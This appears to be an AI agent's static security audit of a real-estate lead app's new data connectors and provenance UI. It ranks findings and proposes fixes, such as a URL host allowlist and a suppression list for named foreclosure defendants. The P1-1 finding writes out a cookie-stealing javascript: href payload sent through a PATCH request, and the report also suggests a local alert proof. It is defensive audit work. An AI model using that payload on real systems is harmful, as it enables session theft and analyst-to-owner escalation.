---
agent: ultron
mode: audit
surface: propsignal
date: 2026-09-08
scope: Uncommitted working tree of Prop-Signal-AI vs HEAD 495b9eb — 2 new keyless connectors (nj_sheriff_sale, nyc_hpd_charges), migration 030, ingest._signal_row, the new feed Signal Ledger UI, connector contract + planner routing
p0_count: 0
p1_count: 1
p2_count: 3
p3_count: 6
vision_topics: 2
top_finding: SignalLedger.tsx:105 type-checks `source_url` and hands it straight to an <a href> — no scheme allowlist, React 18.3 renders javascript:, and CSP 'unsafe-inline' does not block it
---

# PropSignal — provenance connectors + Signal Ledger: security audit — 2026-09-08

## Scope

The uncommitted working tree at `C:\Users\lionelke\Downloads\Prop-Signal-AI`, diffed against `git HEAD 495b9eb`. In scope: `connectors/nj_sheriff_sale.py`, `connectors/nyc_hpd_charges.py`, `connectors/base.py`, `connectors/registry.py`, `migrations/030_signal_provenance.sql`, `ingest.py` (`_signal_row`), `discovery_planner.py`, `web/app/(app)/feed/SignalLedger.tsx`, `feed/page.tsx`, `feed/util.ts`, `web/lib/types.ts`, the three new `scripts/test_*.py`, `web/__tests__/signal-provenance.test.ts`, and `.github/workflows/connector-schema-drift.yml`.

Read-only, static. No production Supabase query, no API quota spent, no build, nothing executed against a live partner. Table sizes and applied-migration state on prod were therefore NOT verified and are called out where they matter (P3-5).

Pre-existing findings carried in `areas/learning/security-ledger.md` (the 018/019 RLS-untested P1, the FastAPI entitlement P2, the seeded demo credential P1, `next@14.2.35` advisories) are NOT re-litigated here — they are out of this change set's scope and already tracked.

## Threat model

Three realistic adversaries at this stage of the product, none of them a nation-state:

1. **An in-org analyst who should not have owner-level reach.** PropSignal is multi-tenant with roles (owner / admin / analyst / member) and an invitation flow. `lead_signals` is writable by anyone at analyst or above and readable by every member. Anything an analyst can write into a free-form JSONB column is untrusted input to the owner's browser. This is the adversary who makes P1-1 real.
2. **A hostile upstream string.** The two new sources are a county-sheriff HTML table and a city Socrata dataset — both public-facing, both carrying free text (docket captions, HPD inspector work-order descriptions) written by third parties. The question is whether that text can break out of a cell, a prompt, or a render.
3. **A NJ foreclosure defendant, or their lawyer.** This is the adversary the code invites for the first time. `nj_sheriff_sale` deliberately harvests the named human that NJ's MOD-IV file suppresses. These are real people in active financial distress, and New Jersey has a statute specifically about republishing home addresses of covered persons.

## Findings

### P0 — fix before next deploy

None. There is no active exposure in this change set: no secret in the diff, no anonymous route, no table without an RLS policy, no injectable query.

### P1 — fix this week

#### [P1-1] `source_url` reaches an anchor `href` with a type check standing in for validation

- **Where:** `web/app/(app)/feed/SignalLedger.tsx:105` and `:151`

```tsx
const href = typeof prov.source_url === "string" ? prov.source_url : null;
// ...
<a className="ledger-src-link" href={href} target="_blank" rel="noreferrer noopener">source</a>
```

- **What:** `prov` is `r.metadata`, the JSONB column on `lead_signals`, cast through `as unknown as LedgerRow[]` — so the "type" is a compile-time fiction over whatever the row actually holds. `typeof x === "string"` establishes that the value is a string. It establishes nothing about the scheme, and nothing about the host. There is no `new URL()` parse, no https-only check, and no allowlist of `salesweb.civilview.com` / `data.cityofnewyork.us` — the only two hosts this feature is ever supposed to link to.

  Three things have to be true for this to matter, and all three are:

  - **The column is writable by a non-owner.** `migrations/002_phase3_refactor.sql:285-289` — `ls_insert` and `ls_update` are `TO authenticated WITH CHECK (has_org_role(org_id, 'owner','admin','analyst'))`. `ls_select` is `is_org_member(org_id)`. An analyst writes; every member, including the owner, reads.
  - **React does not stop it.** `web/node_modules/react/package.json` is 18.3.1. React logs a dev-mode warning for `javascript:` hrefs and renders them anyway; the version that throws is React 19.
  - **The CSP does not stop it.** `web/next.config.mjs:56` — `script-src 'self' 'unsafe-inline'`. Under CSP3, `javascript:` URLs are governed by `script-src` and are *permitted* when `'unsafe-inline'` is present. The header is otherwise good (frame-ancestors none, object-src none, base-uri self) and does not help here.

- **Why it matters:** An analyst runs one `PATCH /rest/v1/lead_signals?id=eq.<id>` setting `metadata.source_url` to `javascript:fetch('https://x/'+document.cookie)` — or anything that drives the victim's own authenticated PostgREST session. The owner opens `/feed`, sees a normal-looking "source" link on a normal-looking signal row, clicks it, and the payload runs on the app origin with the owner's session. Privilege escalation from analyst to owner via a link the UI presents as evidence. It is not anonymous and it needs a click; that is why it is P1 and not P0.

  Today neither shipping connector supplies an attacker-controlled `source_url` — `nj_sheriff_sale.py:263` builds it from `_BASE` plus an integer from a module-level dict, and `nyc_hpd_charges.py:197` uses the `_PORTAL_PAGE` constant. That is not the control. The control is supposed to be at the render, and `web/lib/types.ts` types the object as `[key: string]: unknown` while the migration comment invites future connectors to add identifiers — so the next connector to put a partner-supplied URL there inherits an unguarded sink.

  This is also the fourth instance of the pattern the ledger already named on 2026-08-29: *guards in this repo keep constraining the description of a thing rather than the thing*. `typeof === "string"` describes the value. It does not constrain where it points.

- **Fix (S):** validate at the render, in `feed/util.ts`, and use it as the only way an href is produced.

```ts
// util.ts
const SOURCE_HOSTS = new Set([
  "salesweb.civilview.com",
  "data.cityofnewyork.us",
  "a836-acris.nyc.gov",
]);

/** A provenance URL is renderable only if it is https and points at a source we publish. */
export function safeSourceUrl(v: unknown): string | null {
  if (typeof v !== "string") return null;
  let u: URL;
  try { u = new URL(v); } catch { return null; }
  if (u.protocol !== "https:") return null;
  if (!SOURCE_HOSTS.has(u.hostname)) return null;
  return u.toString();
}
```

```tsx
// SignalLedger.tsx
const href = safeSourceUrl(prov.source_url);
```

  The allowlist is the load-bearing half. A scheme check alone still lets an insider point the "source" link at a phishing page wearing the product's own credibility. Keep `rel="noreferrer noopener"` — it is already correct.

- **Effort:** S

### P2 — fix this month

#### [P2-1] Named foreclosure defendants are ingested with no suppression or takedown path

- **Where:** `connectors/nj_sheriff_sale.py:210-230` (`_primary_defendant`), `:259`, `:267` (`defendant_caption` persisted into `lead_signals.metadata`), and the ingest path at `ingest.py:349` (`owner_name` onto the `leads` row)
- **What:** This connector's stated purpose is to produce the named human that every other free NJ source withholds — the module docstring at `:9-18` says so explicitly, and correctly notes that MOD-IV's `OWNER_NAME` column is blank statewide under Daniel's Law (P.L.2021 c.371). The connector routes around that by taking the name from a foreclosure docket caption instead. The data is public record; the product's copy of it is a commercial database of named individuals in active financial distress, with home addresses, stored in Supabase and rendered in a client-facing UI.

  Daniel's Law gives *covered persons* — judges, prosecutors, law-enforcement officers, and members of their households — a right to demand that a person or business stop disclosing their home address, with a compliance clock and statutory damages attached. A sheriff-sale docket does not exclude covered persons; judges get foreclosed on too. The court-record carve-out protects the court's own publication, not a downstream commercial republisher. There is no suppression list, no takedown endpoint, and no `deleted_at`-style tombstone on this data path, so the only response available to a demand today is a manual DELETE that the next sweep re-inserts.

  I am flagging the control gap, not rendering a legal opinion — the statute's reach over a re-publisher is exactly the question a lawyer should answer before the first NJ sweep runs in anger.
- **Why it matters:** The failure mode is not a breach, it is a letter. A single covered person on a Bergen County docket generates an obligation the system cannot satisfy, and re-inserting after a removal demand is worse than never having ingested.
- **Fix (M):** a `suppressed_parties` table (normalized name + normalized address, org-independent), checked in `ingest._insert_lead` before the insert and in `nj_sheriff_sale.parse_listing` before the lead is built, plus a documented intake address. Cheap version that unblocks shipping today: gate `nj_sheriff_sale` behind an env flag and get the legal read before flipping it.
- **Effort:** M (S for the flag)

#### [P2-2] `_selection_rank` governs auto-selection only — an explicit `partner_key` still reaches a spending connector

- **Where:** `discovery_planner.py:59-88` (the fix), versus `api/main.py:969-994` and `agents/discover.py:117-154` (the paths it does not cover)
- **What:** The keyless-before-keyed ordering is correct and does what the docstring claims: `spend_capable = 1 if partner.get("secret_key")` sorts first, so `plan_discovery` will not fall through from an out-of-coverage ACRIS to RentCast on an NJ query. Verified.

  But `plan_discovery` is one of three ways a connector runs. `POST /discovery/run` resolves `get_partner(req.partner_key)` straight from the caller's request body and executes it (`api/main.py:972`, `:993`) — the planner is never consulted. And `agents/discover.py:117` reads `partner_key` off a stored `discovery_jobs` row and runs it on the scheduled sweep. A saved job with `partner_key: "rentcast"` spends on a cron with nothing in this change set re-evaluating it.

  Practical exposure today is near zero, and that should be said plainly: `is_configured()` gates every keyed partner and no paid key is set, RentCast's own `_request` is budget-ledgered per `connectors/rentcast.py:420-425`, and `_authorize_org_run` gates the API path. The gap is that the guard was placed on the ranking function rather than on the seam where a billable request is authorized.
- **Fix (S):** put the check where the spend happens, not where the sort happens. In `agents/discover.py._run_one_job` and the `/discovery/run` handler, refuse a `secret_key`-bearing partner unless an explicit `allow_spend=true` is present on the job/request, and log the refusal. One predicate, both call sites.
- **Effort:** S

#### [P2-3] The two new connectors are the first free sources that can exhaust the RentCast free quota in a single sweep

- **Where:** `connectors/nj_sheriff_sale.py:122` and `connectors/nyc_hpd_charges.py:89` (`_MAX_ROWS = 500`), against `ingest.py:584` (`check_exclusion` per candidate) and `connectors/rentcast_budget.py:89` (`_DEFAULT_CEILING = 45`, under a 50/month free tier)
- **What:** Every ingested candidate burns exactly one RentCast exclusion-gate call. Until now the free lane produced thin NJ results; that was the bug this change set fixes. The consequence is that the free lane can now produce 500 rows in one call against a 45-request monthly ceiling.

  This is not unbounded spend — `ingest.py` correctly `break`s on `budget_refused(check)` and leaves the unchecked candidates untouched rather than writing false exclusions, which is the right behavior and was itself a past defect. It is a quota-exhaustion and availability property: one 500-row Bergen sweep consumes the month, and the remaining ~455 candidates sit uningested until the 30-day window rolls.
- **Fix (S):** cap the per-run `limit` for these two connectors at `rentcast_budget.remaining()` when the gate is enabled, and surface the ceiling in the run note the way `plan_discovery` already surfaces the coverage note. Alternatively lower `_MAX_ROWS` to something inside one month's quota and make widening it deliberate.
- **Effort:** S

### P3 — backlog

#### [P3-1] Raw PostgREST error text rendered to the client

`web/app/(app)/feed/SignalLedger.tsx:65` — `Ledger unavailable: {error.message}`. PostgREST error messages carry policy names, column names, and hint text. Authenticated-only, low value to an attacker, but it hands an in-org user a free schema oracle. Log the message server-side, render a generic string. **Effort: XS.**

#### [P3-2] `_sanitize_text` does not recurse into nested provenance values

`connectors/base.py:186-189` — `{k: (_sanitize_text(v, max_len=300) if isinstance(v, str) else v) ...}`. Only top-level strings are cleaned; a dict or list value passes through raw into the DB. Neither shipping connector nests, and the UI escapes text children, so nothing is reachable today. It is on the backlog because the type in `web/lib/types.ts` is `[key: string]: unknown` — the contract permits what the sanitizer does not handle. **Effort: XS.**

#### [P3-3] Foreclosure-defendant names egress to Groq when `GROQ_API_KEY` is set

`agent.py:373-377` — `_active_backend()` returns `"groq"` *before* checking `ANTHROPIC_API_KEY`, and `agent.py:441-448` includes `owner_name` in the `leads_payload` sent to the model. This is pre-existing architecture, but the change set materially alters what class of person flows through it: `nj_sheriff_sale` is the first connector producing named individuals in active financial distress at volume. Worth a deliberate decision about which provider sees that, rather than inheriting a precedence order. **Effort: XS to change the order; the decision is the work.**

#### [P3-4] The new test suite pins the happy path only

`web/__tests__/signal-provenance.test.ts:23,34` — both fixtures use benign `https://` source URLs. There is no `javascript:`, no `data:`, no off-host case. Land P1-1 with a fixture that asserts each of those renders no anchor, so the fix is known to catch the real bug rather than merely to pass. **Effort: XS.**

#### [P3-5] `CREATE INDEX` without `CONCURRENTLY` takes a write-blocking lock

`migrations/030_signal_provenance.sql:54-56`. A plain `CREATE INDEX` holds a `SHARE` lock on `lead_signals` for the build duration, blocking every INSERT/UPDATE/DELETE on that table. `CONCURRENTLY` cannot run inside the `BEGIN`/`COMMIT` block the migration uses, so it would need the transaction dropped. On PropSignal's current row count this is almost certainly sub-second — but I did not query prod, so that is an assumption, not a verification. Check `SELECT count(*) FROM lead_signals` before applying; if it is large, split the index out of the transaction and use `CONCURRENTLY`. **Effort: XS.**

#### [P3-6] `detected_at` is written from a partner field with no upper bound

`ingest.py:324-327` pops `detected_at` out of the provenance dict and writes it to the column with no validation. For `nyc_hpd_charges` that value originates in `hwocreatedate`, a Socrata field. `migrations/021_*.sql:118-120` computes `decay := GREATEST(0.0, 1 - (age_days / GREATEST(1, decay_days)))` — the floor is clamped, the ceiling is not, so a future-dated row yields `decay > 1`. Blast radius is bounded by `v_distress := LEAST(v_cap, v_distress)` at `:155`, so the worst case is a lead pinned at maximum distress rather than an arbitrary score, which is why this is P3 and not P2. Clamp with `LEAST(1.0, ...)` in the scoring function, or reject a future `detected_at` in `_signal_row`. **Effort: XS.**

## Verified clean — stated plainly, not padded

These were checked against the specific questions asked and are genuinely fine.

- **SoQL injection into the Socrata `$where` (item 1, backend half).** `connectors/nyc_hpd_charges.py:284-300`. `min_charge` is `float()`-coerced before interpolation; `borough` is resolved through the `_BOROUGHS` dict and an unknown key returns `[]` rather than passing through; `zipcode` is `re.sub(r"\D","",...)[:5]` and dropped unless exactly 5 digits; `cutoff` is our own `datetime`. No caller-supplied string reaches the clause. Clean.
- **XSS everywhere other than the href (item 1).** Every other provenance value renders as a React text child — `{detail}` at `SignalLedger.tsx:145`, `{sourceLabel(r.source, prov)}` at `:126`, `{lead?.property_address}` at `:119` — all auto-escaped. `provenanceLine` in `feed/util.ts` returns a plain joined string and is never fed to a markup sink. Zero `dangerouslySetInnerHTML`, `innerHTML`, or `eval` anywhere under `web/app`, `web/lib`, or `web/components`. The one hit in the tree is a comment in `ContactTabs.tsx:468` saying not to use it.
- **Prompt injection (item 2) — verified, not accepted.** The claim was checked from both ends. `llm_search` at `agent.py:441-448` selects a **fixed column list** off the leads DataFrame: `id, property_address, owner_name, tier, lead_score, intent_score, signals_detected, signal_type, state, county, estimated_value, status, urgency, absentee_owner, ownership_length_years, date_detected`. `metadata` / `signal_provenance` is not in it and does not exist on that frame, so `defendant_caption`, `plaintiff`, `work_description`, and `hwostatusreason` **never reach a model at all**. The two fields that do reach it, `owner_name` and `property_address`, pass through `_sanitize_text` in `RawLead.__post_init__` (`connectors/base.py:137-138`) on every connector, this one included. Provenance strings are *additionally* sanitized at `base.py:186-189` for the DB/UI path. Both halves of the claim hold. One honest caveat for the record: for the new fields the load-bearing control is *exclusion from the payload*, not sanitization — if anyone later adds `metadata` to `leads_payload`, the defense that is doing the work today silently disappears.
- **SSRF (item 3).** Both connectors call `safe_get` exclusively — `nj_sheriff_sale.py:300`, `nyc_hpd_charges.py:308` and `:342` — and neither uses `httpx` directly. Redirect handling is correct: `safe_fetch.py:155` sets `kwargs.setdefault("follow_redirects", False)` and neither new connector overrides it, so the "validate the first URL then follow blindly" failure is structurally absent. Target hostnames are module-level constants (`_BASE`, `_URL`), never assembled from partner data, so no new user-controlled fetch path was introduced. The pre-existing DNS-rebinding TOCTOU in `safe_get` (it resolves the host for validation, then hands the URL string to `httpx`, which resolves again) is unchanged and not widened by this change set.
- **PII in logs, CI, and disk (item 4).** Neither connector logs a defendant name, address, or caption. The failure paths log a county id and a truncated exception string (`nj_sheriff_sale.py:312`, `nyc_hpd_charges.py:319`) — an `httpx` error carries a URL and status, not a row. `ingest.py:383`'s `print(f"lead insert failed: {e}")` is an `httpx.HTTPStatusError`, whose message is status + URL and does not include the response body. `scripts/test_connectors_schema.py:344-352` prints field **names** only, never values, so the new live probes cannot leak a defendant into a GitHub Actions log — and `schema-check` is gated to `schedule`/`workflow_dispatch` anyway, while the two connector suites run in the PR-triggered job with `PROPSIGNAL_SKIP_LIVE: "1"`. No connector writes partner rows to disk. `*.log` is gitignored (`.gitignore:15`) and `git ls-files` returns zero tracked `.log` files. There is one residual PII-to-local-disk path — `ingest.py:397` prints `address=...[:60]` on a schema-drift event into stdout, which lands in `api.log` — but that is local, gitignored, drift-only, and pre-existing.
- **Migration 030 safety and reversibility (item 5).** No `ALTER`, no `UPDATE`, no `DELETE`, no `DROP`. It is one `CREATE INDEX IF NOT EXISTS` and two `COMMENT ON COLUMN`, wrapped in `BEGIN`/`COMMIT`. Idempotent, no data loss possible, and reversible with a one-line `DROP INDEX lead_signals_org_recent_idx`. The partial predicate (`WHERE invalidated_at IS NULL`) matches the query's actual shape. The only caveat is the lock, filed as P3-5. The decision not to backfill is right: provenance that was never captured cannot be reconstructed, and the alternative is inventing evidence.

## Not checked

- **Live Supabase.** RLS policies were read from `migrations/002_phase3_refactor.sql` as written, not verified applied on the prod project. The `has_org_role` / `is_org_member` bodies were not re-derived. Per the constraint, nothing was run against production.
- **`lead_signals` row count**, which is the input to the P3-5 lock question.
- **Runtime behavior of the new UI.** No build, no render, no browser. The React 18.3 `javascript:` href behavior is asserted from the installed version (`18.3.1`) and the documented React 19 change, not from a live click. If you want it settled before spending effort on P1-1, the two-minute proof is to write a `javascript:alert(1)` into one `lead_signals.metadata` row on a **local** instance and click the link.
- **The other 15 partners in the registry.** Only the two new entries and the ranking function were read.
- **`agents/discover.py` end to end.** Read only around the partner-selection seam for P2-2.

## For Vision (knowledge-gap topics)

- Why a scheme-and-host allowlist, not escaping or a type check, is the only real control on a data-supplied URL reaching an `href` — and why a CSP carrying `script-src 'unsafe-inline'` provides no backstop against `javascript:` navigation  [ultron propsignal 2026-09-08 P1]
- How Postgres RLS role grants define the real trust boundary for free-form JSONB columns: any column a lower-privileged in-org role can write is untrusted input to every higher-privileged member's browser  [ultron propsignal 2026-09-08 P1]

## Next pass

Two things would deepen this. First, a live RLS verification on the prod project for `lead_signals` specifically — `ls_insert`/`ls_update` are the mechanism that turns P1-1 from theoretical into an analyst-to-owner escalation, and they have never been cross-tenant tested (the 2026-06-29 P1 in the ledger covers 018/019, not 002's signal policies). Second, once P1-1 lands, re-audit the fix itself: the ledger's own durable lesson from 2026-08-17 is that a remediation is new code and shipped a regression worse than the finding. Surface to audit next: the `/discovery/run` authorization + entitlement seam, which is where P2-2 actually lives and which still carries the open 2026-06-29 entitlement P2.
